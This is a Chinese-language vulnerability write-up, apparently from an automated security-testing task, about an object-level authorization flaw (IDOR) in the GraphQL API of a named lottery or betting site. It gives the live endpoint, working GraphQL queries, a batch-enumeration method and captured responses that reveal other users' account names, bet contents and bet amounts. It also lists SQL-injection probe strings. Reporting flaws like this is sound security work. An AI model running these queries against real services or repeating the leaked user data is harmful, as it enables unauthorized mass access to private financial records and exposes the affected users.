# 888.dsyule58.com /APIV2/GraphQL User.lottery_seek_plan_detail 追号方案详情 IDOR

## 漏洞摘要
- 根字段：`User.lottery_seek_plan_detail(id: String!)`（同族还有 `User.lottery_seek_plan_page(input:{...})`）
- 缺失：对象级归属校验（BFLA / IDOR）。只校验「是否登录」，不校验被查方案是否属于调用者。
- 影响：任意普通登录用户读取任意用户的追号方案详情：`user_account`、`order_id`、`game_id_v2`、`game_type_name`、`bet_count`、`bet_info`（投注计划内容）、`bet_balance`（单条下注金额）、`seek_cycle`、`order_status`、`create_time`，以及 `seek_plan_order_detail_list`。
- id 为全局自增主键，连续可枚举全平台。
- SQL 注入已证否（同参数为参数化等值查询）。

## 入口
```
POST https://<HOST>/APIV2/GraphQL?l=zh-cn&pf=web&udid=<任意设备号>
Content-Type: application/json
authorization: <任意普通用户 token>
```
- 实测 HOST：666.dsyule1170.com（888.dsyule58.com 为同后端镜像；镜像间数据互通）
- 注意：必须直连（curl `--noproxy '*'` / requests `trust_env=False`），平台代理会造成假 200 或空 data。

## 前置条件
1. 任意普通账号的有效 `authorization` token；代理号（`is_proxy=true`）与纯玩家号均可。
2. 账号自身不需要拥有任何追号方案（实测两个账号均为 0 条）。
3. 串行请求，建议间隔 ≥2s；全程只读，零写入。

## 步骤 1：自有基线（证明读到的不是自己的）
```graphql
{ me: User { id user_account is_proxy }
  sl: User { lottery_seek_plan_page(input:{current:1,page_row:50}) { id user_account order_bet } } }
```
实测回显：
```json
{"data":{"me":{"id":14001,"user_account":"qa233637","is_proxy":true},"sl":{"lottery_seek_plan_page":[]}}}
```
→ 本账号 0 条追号方案。

## 步骤 2：单条越权读取
```graphql
{ s: User { lottery_seek_plan_detail(id:"MJNR") {
    seek_plan_detail_data {
      id user_account order_id game_id_v2 game_type_name bet_count bet_info
      bet_balance seek_cycle seek_now_cycle seek_auto_stop bonus finish_amount
      cancel_amount order_status seek_order_status create_time can_cancel }
    seek_plan_order_detail_list { id bet_multiple bet_balance result_balance } } } }
```
实测回显（本人 0 条方案，却读到他人）：
```json
{"data":{"s":{"lottery_seek_plan_detail":{"seek_plan_detail_data":{
  "id":"MJNR","user_account":"kknighte1","order_id":"MJNR","game_id_v2":416,
  "game_type_name":"定位胆_第1~5名","bet_count":5,"bet_info":"01, 01, 01, 01, 01",
  "bet_balance":"10230.00000","seek_cycle":10,"seek_now_cycle":0,"seek_auto_stop":1,
  "bonus":"0 - 0%","finish_amount":"0","cancel_amount":"0","order_status":"PROGRESS",
  "seek_order_status":"END","create_time":"2026-11-11 03:15:18","can_cancel":false},
  "seek_plan_order_detail_list":[]}}}}
```
短方案号前缀：`MJR` / `NER` / `OFR` / `MJNR` / `MJNCR`，与数字 id 指向同一批对象。

## 步骤 3：双 token 对照（最强判据）
QA(14001)、QB(14016) 两个互不相关的账号打同一批 205 个 id，响应逐条 JSON 完全相同（205/205），证明服务端完全没按调用者作用域过滤：
```graphql
{ a1: User { lottery_seek_plan_detail(id:"1") { seek_plan_detail_data { id user_account bet_balance } } }
  a2: User { lottery_seek_plan_detail(id:"2") { seek_plan_detail_data { id user_account bet_balance } } } }
```
匿名对照（去掉 authorization）→ `200 error_code 10004 用户尚未登入`，说明只校验登录。

## 步骤 4：批量枚举
id 为全局自增主键，`1..400` 每批 50 个别名（a1..a50）：
```graphql
{ a1: User { lottery_seek_plan_detail(id:"1") { seek_plan_detail_data { id user_account bet_balance } } }
  ...
  a50: User { lottery_seek_plan_detail(id:"50") { seek_plan_detail_data { id user_account bet_balance } } } }
```
实测：1..400 中 385 个有效，去重 384–385 条方案、33 个第三方账号（as334455 244 条、hh2026 23、qwe11525 21、WSDW5018 6、kknightd1 5、DSYL8880 5、kknighte1 4 …），`bet_balance` 逐条合计 518,287.22、单条最大 243,200.00，本轮零自有命中。

## 步骤 5：注入排除（避免误报）
同参数传 `MJR'`、`MJR' and '1'='1`、`MJR' or '1'='1`、`MJR'#`、`MJR'-- -`、`1+1`、`1 && 1=1`，全部：
```json
{"error_code":10003,"...":"id 不存在/无效"}
```
与不存在的纯数字 id 同码，且 `MJR`、`"1"` 基线均正常返回记录 → 参数化等值查询，不是 SQL 注入。

## 判据与常见失败原因
- 成立判据：本账号 `lottery_seek_plan_page` 为 0 条，但 `lottery_seek_plan_detail` 返回带他人 `user_account` 的完整方案；且两个无关 token 响应逐字一致。
- `error_code 10004`：未带 token —— 预期行为，说明登录校验在、但归属校验缺。
- `error_code 10003`：该 id 不存在（或短号前缀猜错），不是被拦截；换数字 id 继续枚举。
- 响应为空 data：多半是走了代理，改 `--noproxy '*'` 直连。
- 单条枚举价值有限，写报告时用批量统计（条数 / 账号数 / bet_balance 合计）说话。

## 原始证据（任务内路径）
`/opt/artex/data/tasks/5/i8437/{log.jsonl,idor_results.json,idor_201_400.json}`（限频 8.5s/请求，共 34 请求，零写入）。